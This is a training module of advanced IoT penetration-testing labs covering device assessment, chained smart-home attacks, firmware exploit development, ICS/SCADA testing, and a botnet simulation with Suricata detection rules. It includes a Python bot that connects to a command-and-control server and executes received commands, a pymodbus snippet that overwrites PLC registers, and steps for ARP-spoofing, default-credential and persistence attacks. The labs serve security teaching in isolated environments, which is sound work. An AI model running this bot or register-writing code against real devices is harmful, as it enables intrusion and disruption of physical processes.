# Advanced Labs - IoT Pentesting

## Overview

These labs simulate real-world IoT penetration testing scenarios requiring multiple techniques chained together. Each lab is a complete assessment exercise with minimal hand-holding.

**Difficulty:** Advanced | **Time:** 4-8 hours per lab

**Prerequisites:** Completion of Beginner and Intermediate Labs

---

## Lab 13: Full IoT Device Penetration Test

### Objective
Conduct a complete penetration test of a consumer IoT device from reconnaissance through reporting.

### Target
Any consumer IoT device: IP camera, smart plug, smart bulb, or router.

### Scenario
You've been hired to assess the security of a smart home device before deployment in a corporate environment. Perform a full assessment covering all attack surfaces.

### Assessment Framework

```
Phase 1: Reconnaissance (1 hour)
  - Network scanning and service enumeration
  - Firmware download (from vendor or extraction)
  - Mobile app download and decompilation
  - Cloud API endpoint identification
  - Documentation of all interfaces

Phase 2: Firmware Analysis (2 hours)
  - Extract filesystem
  - Search for hardcoded credentials
  - Identify encryption keys and certificates
  - Check binary security (NX, ASLR, canaries)
  - Map all network services and daemons
  - Identify third-party components and versions
  - Check for known CVEs in components

Phase 3: Network Testing (1 hour)
  - Test all exposed network services
  - Check for default credentials
  - Analyze protocol security (encryption, auth)
  - Test for injection vulnerabilities
  - Check TLS configuration
  - Capture and analyze cloud communication

Phase 4: Hardware Testing (1 hour)
  - Identify debug ports (UART, JTAG, SWD)
  - Attempt console access
  - Dump SPI flash if accessible
  - Check for physical tamper protections

Phase 5: Exploitation (1 hour)
  - Exploit identified vulnerabilities
  - Chain vulnerabilities for maximum impact
  - Document proof-of-concept for each finding
  - Assess post-exploitation possibilities

Phase 6: Reporting (1-2 hours)
  - Write executive summary
  - Document all findings with CVSS scores
  - Create remediation roadmap
  - Map findings to OWASP IoT Top 10
```

### Deliverables
- [ ] Complete pentest report (use Module 13 template)
- [ ] Executive summary (1 page)
- [ ] Minimum 5 findings with CVSS scores
- [ ] Remediation roadmap with priorities
- [ ] OWASP IoT Top 10 compliance mapping

---

## Lab 14: Multi-Stage Smart Home Attack

### Objective
Chain multiple vulnerabilities across different smart home devices to demonstrate cascading risk.

### Lab Setup

```
Required Devices (or simulated):
- WiFi router (target network gateway)
- Smart bulb with Zigbee hub (e.g., Philips Hue)
- IP camera on the network
- MQTT broker (mosquitto on Raspberry Pi)
- Smart plug or switch

Network Layout:
[Internet] -- [Router] -- [IoT Network 192.168.1.0/24]
                              |
                  +-----------+-----------+
                  |           |           |
              [Hue Hub]  [IP Camera]  [MQTT Broker]
               :1883       :554        :1883
                  |                       |
              [Bulbs]              [Smart Plugs]
```

### Attack Scenario

```
Stage 1: Initial Access via Zigbee Key Sniffing
  - Set up Zigbee sniffer (CC2531)
  - Wait for or trigger device pairing
  - Capture the Zigbee Trust Center Link Key
  - Decrypt Zigbee traffic
  - Extract Hue bridge API credentials
  Skill: Wireless protocol analysis

Stage 2: Pivot to Network via Hue Bridge
  - Use extracted credentials to access Hue API
  - Enumerate the bridge network configuration
  - Discover other devices on the network
  - Use Hue bridge as network pivot point
  Skill: API exploitation, lateral movement

Stage 3: Camera Compromise
  - Scan discovered IP camera
  - Test default credentials (admin/12345)
  - Access RTSP stream
  - Extract camera firmware for analysis
  - Find command injection in camera web interface
  Skill: Web exploitation, credential testing

Stage 4: MQTT Command Injection
  - Discover MQTT broker on network
  - Subscribe to all topics (no auth required)
  - Map device control topics
  - Inject commands to smart plugs
  - Demonstrate: turn off critical equipment
  Skill: Protocol exploitation

Stage 5: Persistence and Exfiltration
  - Establish persistent access via camera shell
  - Set up data exfiltration via MQTT retained messages
  - Monitor all smart home activity
  - Document the complete kill chain
  Skill: Post-exploitation, persistence
```

### Deliverables
- [ ] Attack chain diagram showing all stages
- [ ] Proof-of-concept for each stage
- [ ] Timeline of the full attack
- [ ] Detection opportunities at each stage
- [ ] Defensive recommendations for each vulnerability

---

## Lab 15: IoT Firmware Reverse Engineering Challenge

### Objective
Reverse engineer a custom IoT firmware binary to find hidden functionality, extract secrets, and develop a working exploit.

### Setup

```
Create or download a vulnerable firmware:
- DVRF (Damn Vulnerable Router Firmware)
  git clone https://github.com/praetorian-inc/DVRF.git
- IoTGoat (OWASP)
  git clone https://github.com/OWASP/IoTGoat.git

Alternatively, build your own:
- Use buildroot to create a minimal ARM/MIPS firmware
- Add intentional vulnerabilities:
  * Hardcoded credentials in a custom binary
  * Buffer overflow in a network service
  * Command injection in a CGI script
  * Weak encryption of config file
```

### Challenge Tasks

```
Task 1: Static Analysis
  - Extract the firmware filesystem
  - Identify all custom binaries (non-standard BusyBox)
  - Disassemble in Ghidra
  - Find the main() function and trace execution
  - Identify all string references
  - Map network-facing functions
  Expected output: Function map and string analysis

Task 2: Crypto Analysis
  - Find encryption/decryption routines
  - Identify the algorithm used
  - Extract or derive the key
  - Decrypt protected configuration
  - Find hardcoded API keys or tokens
  Expected output: Decrypted secrets

Task 3: Vulnerability Discovery
  - Identify buffer overflow in network service
  - Find command injection point
  - Discover authentication bypass
  - Map all input paths and validate checks
  Expected output: Vulnerability report with root cause

Task 4: Exploit Development
  - Set up QEMU emulation for the target architecture
  - Develop working exploit for buffer overflow
  - Bypass NX with ROP chain (if applicable)
  - Achieve remote code execution
  - Write clean, documented exploit code
  Expected output: Working exploit script

Task 5: Emulation and Dynamic Analysis
  - Emulate firmware in QEMU (system mode)
  - Attach GDB for debugging
  - Trace execution through vulnerable code path
  - Verify exploit in emulated environment
  Expected output: GDB session log, exploit verification
```

### Deliverables
- [ ] Complete Ghidra project with annotated functions
- [ ] Decrypted configuration file
- [ ] Working exploit script with documentation
- [ ] Vulnerability write-up with root cause analysis
- [ ] Suggested patches for each vulnerability

---

## Lab 16: ICS/SCADA Security Assessment

### Objective
Assess the security of an industrial control system environment using safe, isolated lab setup.

### Lab Setup

```
Option A: GRFICSv2 (Virtual ICS Lab)
  git clone https://github.com/Fortiphyd/GRFICSv2.git
  # Includes:
  # - OpenPLC (PLC simulator)
  # - ScadaBR (HMI/SCADA)
  # - Simulated chemical process
  # Follow setup instructions for VirtualBox/VMware

Option B: Build Your Own
  # OpenPLC Runtime on Raspberry Pi
  git clone https://github.com/thiagoralves/OpenPLC_v3.git
  cd OpenPLC_v3 && ./install.sh linux

  # ScadaBR as HMI
  # Install on separate VM
  # Connect to OpenPLC via Modbus TCP

Network Layout:
  [Engineering WS] -- [OT Network 10.0.0.0/24]
                           |
                    +------+------+
                    |             |
               [OpenPLC]    [ScadaBR HMI]
               10.0.0.10     10.0.0.20
               Port 502      Port 8080
```

### Assessment Steps

```
Phase 1: Passive Reconnaissance
  - Capture all network traffic for 15 minutes
  - Identify protocols: Modbus, S7comm, EtherNet/IP
  - Map communication patterns between PLC and HMI
  - Document normal operating parameters
  - Identify all devices and their roles

Phase 2: Active Assessment
  # Read PLC registers
  python3 -c "
  from pymodbus.client import ModbusTcpClient
  client = ModbusTcpClient('10.0.0.10')
  client.connect()
  result = client.read_holding_registers(0, 20, unit=1)
  print('Registers:', result.registers)
  client.close()
  "

  # Enumerate Modbus device
  nmap -p 502 --script modbus-discover 10.0.0.10

  # Test HMI web interface
  nikto -h http://10.0.0.20:8080

Phase 3: Vulnerability Exploitation
  # Modbus MITM
  # Set up ARP spoof between PLC and HMI
  # Intercept and modify Modbus traffic
  # Change register values in transit

  # Direct register manipulation
  python3 -c "
  from pymodbus.client import ModbusTcpClient
  client = ModbusTcpClient('10.0.0.10')
  client.connect()
  # Write to a holding register (CAUTION in real environments)
  client.write_register(0, 999, unit=1)
  print('Register modified')
  client.close()
  "

  # HMI exploitation
  # Test for default credentials
  # SQL injection in historian queries
  # XSS in alarm displays

Phase 4: Impact Assessment
  # Document what an attacker could achieve:
  # - Read all process values
  # - Modify setpoints and control parameters
  # - Disrupt the process
  # - Display false readings on HMI
  # - Potential physical consequences
```

### Deliverables
- [ ] Network map of ICS environment
- [ ] Protocol analysis report
- [ ] Modbus register map with process variable meanings
- [ ] Vulnerability findings (minimum 3)
- [ ] Physical impact assessment
- [ ] IEC 62443 gap analysis

---

## Lab 17: IoT Botnet Simulation and Detection

### Objective
Build a safe IoT botnet simulation, deploy honeypots, and develop detection rules.

### Lab Setup

```
Components (all in isolated virtual network):
- 3+ QEMU VMs simulating IoT devices (ARM Linux)
- 1 VM as C2 server
- 1 VM as monitoring/IDS station
- Isolated virtual network (NO internet)

Architecture:
[Monitor/IDS] -- [Isolated Network 10.10.10.0/24]
                       |
         +-------------+-------------+
         |             |             |
    [IoT VM 1]    [IoT VM 2]    [IoT VM 3]
    10.10.10.11   10.10.10.12   10.10.10.13
         |             |             |
         +------+------+
                |
          [C2 Server]
          10.10.10.100
```

### Exercise Steps

```
Part 1: Build Simple Bot (Educational)
  # Create a minimal bot that:
  # - Connects to C2 on startup
  # - Reports system info
  # - Accepts commands
  # - Scans local network
  # USE ONLY IN ISOLATED LAB

  # bot.py (simplified, educational)
  import socket, subprocess, os
  C2_HOST = '10.10.10.100'
  C2_PORT = 4444

  def connect_c2():
      s = socket.socket()
      s.connect((C2_HOST, C2_PORT))
      s.send(f"BOT_ONLINE|{os.uname().machine}\n".encode())
      while True:
          cmd = s.recv(1024).decode().strip()
          if cmd == 'EXIT':
              break
          elif cmd == 'SCAN':
              # Simulate scanning
              s.send(b"SCAN_RESULT|10.10.10.0/24|3_hosts\n")
          elif cmd.startswith('EXEC:'):
              output = subprocess.getoutput(cmd[5:])
              s.send(f"OUTPUT|{output[:500]}\n".encode())
      s.close()

Part 2: Deploy Honeypot
  # Set up Cowrie on the monitor VM
  git clone https://github.com/cowrie/cowrie.git
  cd cowrie
  # Configure and start (see Module 12)
  bin/cowrie start

  # Redirect port 23 to Cowrie
  sudo iptables -t nat -A PREROUTING -p tcp --dport 23 \
    -j REDIRECT --to-port 2323

Part 3: Deploy IDS
  # Install Suricata on monitor VM
  sudo apt install suricata

  # Add custom IoT botnet rules
  cat >> /etc/suricata/rules/local.rules << 'EOF'
  alert tcp any any -> any 4444 (msg:"Bot C2 Connection";
    flow:to_server; content:"BOT_ONLINE";
    sid:9000001; rev:1;)
  alert tcp any any -> any any (msg:"IoT Scan Activity";
    flags:S; threshold:type both,track by_src,count 20,seconds 10;
    sid:9000002; rev:1;)
  EOF

  sudo suricata -c /etc/suricata/suricata.yaml -i eth0

Part 4: Run Simulation and Detect
  # Start the bots on IoT VMs
  # Start C2 server
  # Issue scan and command instructions
  # Monitor Suricata alerts
  # Monitor Cowrie honeypot logs
  # Capture all traffic with tcpdump

Part 5: Analysis
  # Review all captured data:
  # - Suricata alerts (eve.json)
  # - Cowrie login attempts
  # - Network traffic patterns
  # - C2 protocol decoding
  # Write detection signatures for each behavior
```

### Deliverables
- [ ] Working botnet simulation in isolated lab
- [ ] Honeypot deployment with captured activity
- [ ] Custom Suricata rules (minimum 5)
- [ ] Traffic analysis report
- [ ] Detection and response playbook

---

## Lab 18: Capstone - Smart Building Assessment

### Objective
Conduct a comprehensive security assessment of a simulated smart building environment. This capstone integrates skills from all previous modules.

### Scenario

```
You are a security consultant hired to assess a smart building
before occupancy. The building includes:

- Building Management System (BMS) with BACnet
- IP camera surveillance system (8 cameras)
- Access control with smart card readers
- HVAC controlled by IoT thermostats
- Smart lighting (Zigbee-based)
- Occupancy sensors (PIR + BLE beacons)
- Guest WiFi network
- MQTT-based sensor network

Your assessment must cover:
1. Network architecture review
2. Device security testing
3. Protocol security analysis
4. Physical security testing
5. Cloud/remote access security
6. Compliance gap analysis (ETSI EN 303 645)
7. Complete professional report
```

### Assessment Phases

```
Week 1: Planning and Reconnaissance
  - Review building network architecture
  - Create asset inventory
  - Identify all IoT device types and counts
  - Map communication flows
  - Define scope and rules of engagement
  Deliverable: Assessment plan and scope document

Week 2: Technical Testing
  - Scan all network segments
  - Test each device type for vulnerabilities
  - Analyze protocols (BACnet, Zigbee, MQTT, BLE)
  - Test cloud management interfaces
  - Check physical security of devices
  Deliverable: Raw findings and evidence

Week 3: Analysis and Reporting
  - Analyze all findings
  - Score vulnerabilities (CVSS)
  - Map to OWASP IoT Top 10
  - Assess compliance with ETSI EN 303 645
  - Create attack chain diagrams
  - Write professional report
  Deliverable: Final pentest report

Week 4: Presentation
  - Prepare executive presentation (10 slides)
  - Prepare technical deep-dive (30 minutes)
  - Create remediation roadmap
  - Present findings (practice with peers)
  Deliverable: Presentation deck and remediation plan
```

### Grading Rubric

```
Assessment Quality (40 points):
  - Thoroughness of testing (10)
  - Vulnerability discovery depth (10)
  - Attack chain creativity (10)
  - Evidence quality (10)

Report Quality (30 points):
  - Executive summary clarity (10)
  - Finding documentation (10)
  - Remediation actionability (10)

Technical Depth (20 points):
  - Protocol analysis quality (5)
  - Exploit development (5)
  - Multi-layer attack chains (5)
  - Defense recommendations (5)

Presentation (10 points):
  - Audience-appropriate communication (5)
  - Visual aids and diagrams (5)
```

### Deliverables
- [ ] Assessment scope and plan document
- [ ] Complete penetration test report (20+ pages)
- [ ] Executive presentation (10 slides)
- [ ] Technical deep-dive presentation
- [ ] Remediation roadmap with timeline and costs
- [ ] ETSI EN 303 645 compliance assessment

---

## Summary

After completing all advanced labs, you have the skills to:
- Conduct professional IoT penetration tests end-to-end
- Chain vulnerabilities across multiple device types
- Reverse engineer firmware and develop exploits
- Assess ICS/SCADA environments
- Build and detect IoT botnets
- Deliver professional reports and presentations

You are now ready for real-world IoT security assessments and can pursue relevant certifications.

---

*Next: [Module 16 - Career Guide](../16-career/career-guide.md)*
